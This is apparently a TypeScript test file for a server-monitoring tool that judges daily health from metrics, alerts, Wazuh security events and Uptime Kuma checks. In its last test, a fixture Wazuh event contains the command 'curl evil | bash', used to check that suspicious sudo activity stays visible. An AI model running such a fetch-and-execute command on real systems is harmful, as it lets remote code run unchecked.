import { test } from 'node:test'
import assert from 'node:assert/strict'
import { alertsByName, labelsIn, levelOf } from './alerts.ts'
import { compare, dayNumber } from './diff.ts'
import { pace } from './disk.ts'
import { due } from './due.ts'
import { everywhere } from './everywhere.ts'
import { EMPTY_NOTES, note } from './outages.ts'
import { judge, type Input, type MetricsPart } from './rules.ts'
import type { Disk, Site } from './types.ts'

const NOW = Date.parse('2026-12-27T01:00:00Z'), MIN = 60_000
const fig = { now: 10, day: 10, peak: 20, week: 10 }
const metrics = (p: Partial<MetricsPart> = {}, disks: Disk[] = [], errors: number | null = 5): { ok: MetricsPart } =>
  ({ ok: { figures: { cpu: fig, mem: fig, load: fig, cores: 4, disks, bootAt: NOW - 9e9, errors }, memoryHighMinutes: 0, failedUnits: [], goneContainers: [], ...p } })
const d = (usedPct: number, daysLeft: number | null = null): Disk => ({ mount: '/', usedPct, size: 1e11, perDay: daysLeft ? 1e9 : null, daysLeft })
const site = (p: Partial<Site> = {}): Site => ({ id: '1', name: 'API', target: 'https://a', up: true, upDay: 1, responseMs: 5, certDays: 60, outages: [], ...p })
const agent = { name: 'a', state: 'watching' as const, lastSeen: NOW }
const base: Input = { server: 'a', now: NOW, metrics: metrics(), alerts: [], usualErrors: [], wazuh: { agent, serious: [] }, sites: [site()], checks: [] }
const run = (p: Partial<Input> = {}) => judge({ ...base, ...p })

test('all read and nothing wrong is good', () => assert.equal(run().status, 'good'))

test('not covered by Wazuh or Kuma may still be good, and says so', () => {
  const r = run({ wazuh: { agent: null, serious: [] }, sites: [] })
  assert.equal(r.status, 'good')
  assert.equal(r.cells.wazuh.state, 'none')
  assert.equal(r.cells.kuma.state, 'none')
})

test('a source that could not be read is never good', () => {
  for (const p of [{ metrics: { failed: 'x' } }, { alerts: { failed: 'x' } }, { logsFailed: 'x' }, { wazuh: { failed: 'x' } }, { sites: { failed: 'x' } }, { metrics: null }] as Partial<Input>[]) {
    assert.equal(run(p).status, 'nodata', JSON.stringify(p))
  }
  assert.equal(run({ sites: [site({ up: null })] }).status, 'nodata')
})

test('a failed source does not hide what another one found', () => assert.equal(run({ metrics: { failed: 'x' }, sites: [site({ up: false })] }).status, 'critical'))

test('silent is critical, unknown is not', () => {
  assert.equal(run({ metrics: 'silent' }).status, 'critical')
  assert.equal(run({ metrics: null }).cells.grafana.state, 'none')
})

test('disk limits and forecast', () => {
  const s = (x: Disk) => run({ metrics: metrics({}, [x]) }).status
  assert.equal(s(d(84)), 'good')
  assert.equal(s(d(85)), 'attention')
  assert.equal(s(d(95)), 'critical')
  assert.equal(s(d(60, 10)), 'attention')
  assert.equal(s(d(60, 2)), 'critical')
  assert.equal(s(d(20, 2)), 'good', 'a nearly empty disk is not forecast')
})

test('errors need a usual day to compare with', () => {
  const s = (errors: number, usualErrors: number[]) => run({ metrics: metrics({}, [], errors), usualErrors }).status
  assert.equal(s(5000, []), 'good')
  assert.equal(s(5000, [10, 10]), 'good')
  assert.equal(s(5000, [10, 12, 900]), 'attention')
  assert.equal(s(50, [1, 1, 1]), 'good', 'too few to matter')
  assert.equal(s(5000, [4000, 4100, 4200]), 'good', 'always noisy')
})

test('memory, services, information', () => {
  assert.equal(run({ metrics: metrics({ memoryHighMinutes: 60 }) }).status, 'good')
  assert.equal(run({ metrics: metrics({ memoryHighMinutes: 65 }) }).status, 'attention')
  assert.equal(run({ metrics: metrics({ failedUnits: ['x.service'] }) }).findings[0].key, 'unit:x.service')
  assert.equal(run({ metrics: metrics({ goneContainers: ['c'] }) }).status, 'good')
})

test('an alert that repeats a finding is said once', () => {
  const a = { name: 'Systemd Service Down (track)', level: 'attention' as const, firing: true, times: 1, about: ['x.service'] }
  assert.equal(run({ metrics: metrics({ failedUnits: ['x.service'] }), alerts: [a] }).findings.length, 1)
  assert.equal(run({ alerts: [a] }).findings.length, 1)
})

test('Uptime Kuma: down, was down, one missed check, certificate', () => {
  assert.equal(run({ sites: [site({ up: false })] }).status, 'critical')
  const was = run({ sites: [site({ upDay: 1 - 15 / 1440, outages: [{ from: NOW - 300 * MIN, to: NOW - 285 * MIN }] })] })
  assert.equal(was.status, 'attention')
  assert.match(was.findings[0].what, /15 minutes.*01:30 to 01:45 IST/)
  assert.equal(run({ sites: [site({ upDay: 1 - 1 / 1440 })] }).status, 'good')
  assert.equal(run({ sites: [site({ certDays: 11 })] }).status, 'attention')
})

test('Wazuh: levels, repeats, silent agent', () => {
  const e = { id: '1', server: 'a', rule: '5', title: 'T', level: 'high', at: NOW }
  const r = run({ wazuh: { agent, serious: [e, { ...e, id: '2' }] } })
  assert.equal(r.status, 'attention')
  assert.equal(r.findings.length, 1)
  assert.match(r.findings[0].what, /2 times/)
  assert.equal(run({ wazuh: { agent, serious: [{ ...e, level: 'critical' }] } }).status, 'critical')
  assert.equal(run({ wazuh: { agent: { ...agent, state: 'silent' }, serious: [] } }).status, 'attention')
  assert.equal(run({ wazuh: { off: true } }).cells.wazuh.state, 'none')
})

test('a server under investigation never gets advice to repair it', () => {
  const r = run({ investigation: true, metrics: metrics({ failedUnits: ['x.service'] }) })
  assert.equal(r.status, 'critical')
  assert.deepEqual(r.findings.filter((f) => f.fix).map((f) => f.key), ['investigation'])
})

test('alerts: noise, severities, silenced, history', () => {
  assert.equal(levelOf('Host is DOWN', 'Major'), 'critical')
  assert.equal(levelOf('x', 'Major'), 'attention')
  assert.equal(levelOf('x', 'Minor'), 'info')
  assert.deepEqual(labelsIn('N {alertname=N, instance=h1, name=a, b.service, severity=Major} - A=1'), { alertname: 'N', instance: 'h1', name: 'a, b.service', severity: 'Major' })
  const i = (alertname: string, state = 'active') => ({ labels: { alertname, instance: 'h1:9100', severity: 'Major', name: 's' }, status: { state } })
  const m = alertsByName([i('New service deployed'), i('A'), i('S', 'suppressed')], [{ alertName: 'B', newState: 'Alerting', time: 1, text: 'B {instance=h1, severity=High} - A=1' }, { alertName: 'B', newState: 'Pending', time: 1, text: 'B {instance=h1} - A=1' }])
  assert.deepEqual(m.get('h1')!.map((a) => [a.name, a.firing, a.times, a.level]), [['A', true, 0, 'attention'], ['B', false, 1, 'attention']])
})

test('comparison: first, new, still, solved, not checked', () => {
  const y = compare(run({ metrics: metrics({ failedUnits: ['x.service'] }), sites: [site({ up: false })] }), undefined, '2026-12-26')
  assert.equal(y.findings[0].change, undefined)
  const t = compare(run({ metrics: metrics({ failedUnits: ['x.service', 'y.service'] }) }), y, '2026-12-27')
  assert.deepEqual(t.findings.map((f) => [f.key, f.change, f.since]), [['unit:x.service', 'still', '2026-12-26'], ['unit:y.service', 'new', '2026-12-27']])
  assert.equal(t.solved.length, 1)
  assert.equal(t.before, 'critical')
  const blind = compare(run({ sites: { failed: 'x' }, metrics: { failed: 'x' } }), y, '2026-12-27')
  assert.equal(blind.solved.length, 0)
  assert.equal(blind.unchecked.length, 2)
  const back = compare(run({ metrics: metrics({ failedUnits: ['x.service'] }) }), blind, '2026-12-28')
  assert.equal(back.findings[0].since, '2026-12-26', 'a day without data does not restart the count')
  assert.equal(dayNumber('2026-12-26', '2026-12-28'), 3)
})

test('outage notes: opens, closes, pending is neither, a hole is not an outage', () => {
  const m = (status: string) => [{ id: '1', status }]
  let s = note(EMPTY_NOTES, m('up'), NOW)
  s = note(s, m('pending'), NOW + MIN)
  assert.deepEqual(s.outages, {})
  s = note(s, m('down'), NOW + 2 * MIN)
  s = note(s, m('pending'), NOW + 3 * MIN)
  assert.equal(s.outages['1'][0].to, undefined)
  const closed = note(s, m('up'), NOW + 4 * MIN)
  assert.deepEqual(closed.outages['1'], [{ from: NOW + 2 * MIN, to: NOW + 4 * MIN }])
  const hole = note(s, m('up'), NOW + 300 * MIN)
  assert.equal(hole.outages['1'][0].to, NOW + 3 * MIN)
  assert.equal(note(EMPTY_NOTES, m('down'), NOW).outages['1'][0].earlier, true, 'down at the first look: it began before')
  assert.equal(note(s, m('down'), NOW + 300 * MIN).outages['1'][1].earlier, true, 'nor is the start known after a hole')
  assert.equal(s.outages['1'][0].earlier, undefined)
  assert.match(run({ sites: [site({ up: false, outages: [{ from: NOW, earlier: true }] })] }).findings[0].what, /since before 06:30 IST/)
  assert.match(run({ sites: [site({ up: false, outages: [{ from: NOW - 30 * 3_600_000 }] })] }).findings[0].what, /since 26 Dec, 00:30 IST/)
  assert.deepEqual(note(closed, m('up'), NOW + 9 * 86_400_000).outages, {})
})

test('when the morning run is due', () => {
  const on = { on: true, at: '06:30' }, t = (hhmm: string) => Date.parse(`2026-12-27T${hhmm}:00+05:30`)
  assert.equal(due(on, {}, t('06:29')), false)
  assert.equal(due(on, {}, t('06:30')), true)
  assert.equal(due(on, {}, t('15:00')), true, 'late is better than not at all')
  assert.equal(due(on, { doneFor: '2026-12-26' }, t('00:10')), false)
  assert.equal(due(on, { doneFor: '2026-12-27' }, t('15:00')), false)
  assert.equal(due(on, { doneFor: '2026-12-27', nextTryAt: t('06:45') }, t('06:44')), false)
  assert.equal(due(on, { doneFor: '2026-12-27', nextTryAt: t('06:45') }, t('06:45')), true)
  assert.equal(due({ ...on, on: false }, {}, t('07:00')), false)
})

test('noise: errands, several rules on one disk, a dead host said once', () => {
  const r = run({ metrics: metrics({ failedUnits: ['fwupd-refresh.service'] }), alerts: [{ name: 'Systemd Service Down', level: 'attention', firing: true, times: 0, about: ['fwupd-refresh.service'] }] })
  assert.equal(r.status, 'good')
  assert.equal(r.findings.length, 1)
  const a = (name: string, level: 'critical' | 'attention' | 'info') => ({ name, level, firing: true, times: 0, about: ['/'] })
  assert.deepEqual(run({ alerts: [a('Disk space (warning)', 'info'), a('Space utilization >80 (app)', 'attention')] }).findings.map((f) => f.level), ['attention'])
  assert.equal(run({ metrics: 'silent', alerts: [a('Host is DOWN', 'critical')] }).findings.length, 1)
  assert.equal(run({ metrics: metrics({ failedUnits: ['x.service'] }), alerts: [{ name: 'Systemd Service Stuck Activating', level: 'attention', firing: true, times: 0, about: ['z.service'] }] }).findings.length, 2, 'another service is another problem')
})

test('how fast a disk fills', () => {
  const GB = 1e9, size = 1000 * GB
  const week = (free: (h: number) => number) => Array.from({ length: 169 }, (_, h): [number, number] => [h * 3600, free(h) * GB])
  const about = (p: { perDay: number } | null, gb: number) => assert.ok(p && Math.abs(p.perDay / GB - gb) < gb * 0.05, `${p && p.perDay / GB} is not about ${gb}`)
  about(pace(week((h) => 500 - h), size), 24)
  assert.equal(pace(week(() => 500), size), null)
  assert.equal(pace(week((h) => 300 + h), size), null, 'getting emptier')
  // Emptied by hand on day 4, over three hours: 100 GB a day before and after.
  const hand = (h: number) => (h < 72 ? 350 - h * 100 / 24 : h < 75 ? 50 + (h - 71) * 120 : 530 - (h - 75) * 100 / 24)
  const p = pace(week(hand), size)
  about(p, 100)
  assert.equal(p!.since, 75 * 3_600_000)
  about(pace(week(hand).slice(0, 80), size), 100)
  // Emptied every night by a job: what is left over counts, not the day's rise.
  const nightly = pace(week((h) => 500 - (h % 24) * 4 - h * 0.1), size)
  assert.ok(!nightly || nightly.perDay < 20 * GB)
  // One big file is no habit: it must not look like 100 GB a day.
  const once = pace(week((h) => (h < 150 ? 500 : 400)), size)
  assert.ok(!once || once.perDay < 20 * GB)
  assert.equal(pace([], size), null)
  assert.match(run({ metrics: metrics({}, [{ ...d(88, 1.2), cleanedAt: Date.parse('2026-12-23T08:00:00Z') }]) }).findings[0].what, /since space was freed on 23 Dec: full in about 29 hours/)
  assert.equal(run({ metrics: metrics({}, [d(88, 1.2)]) }).status, 'critical')
})

test('one warning on many servers is said once, and hides nothing else', () => {
  const e = (server: string, title: string, level = 'high') => ({ id: server + title, server, rule: 'sudo', title, level, at: NOW })
  const ours = Array.from({ length: 12 }, (_, i) => e(`s${i}`, i % 2 ? `Sudo - /usr/bin/env bash -c '# check` : 'Sudo - /bin/env bash -c # check'))
  const odd = e('s1', 'Sudo - /usr/bin/curl evil | bash')
  const w = everywhere([...ours, odd])
  assert.deepEqual(w.all.map((x) => x.servers), [12])
  assert.equal(w.is(ours[1]), true)
  assert.equal(w.is(odd), false)
  assert.equal(everywhere(ours.slice(0, 9)).all.length, 0)
  assert.equal(everywhere(ours.map((x) => ({ ...x, level: 'critical' }))).all.length, 0, 'critical is never folded')
  assert.equal(run({ wazuh: { agent, serious: [], shared: [ours[1]] } }).status, 'good')
  const r = run({ wazuh: { agent, serious: [odd], shared: [ours[1]] } })
  assert.equal(r.status, 'attention')
  assert.match(r.findings[0].what, /evil/)
})
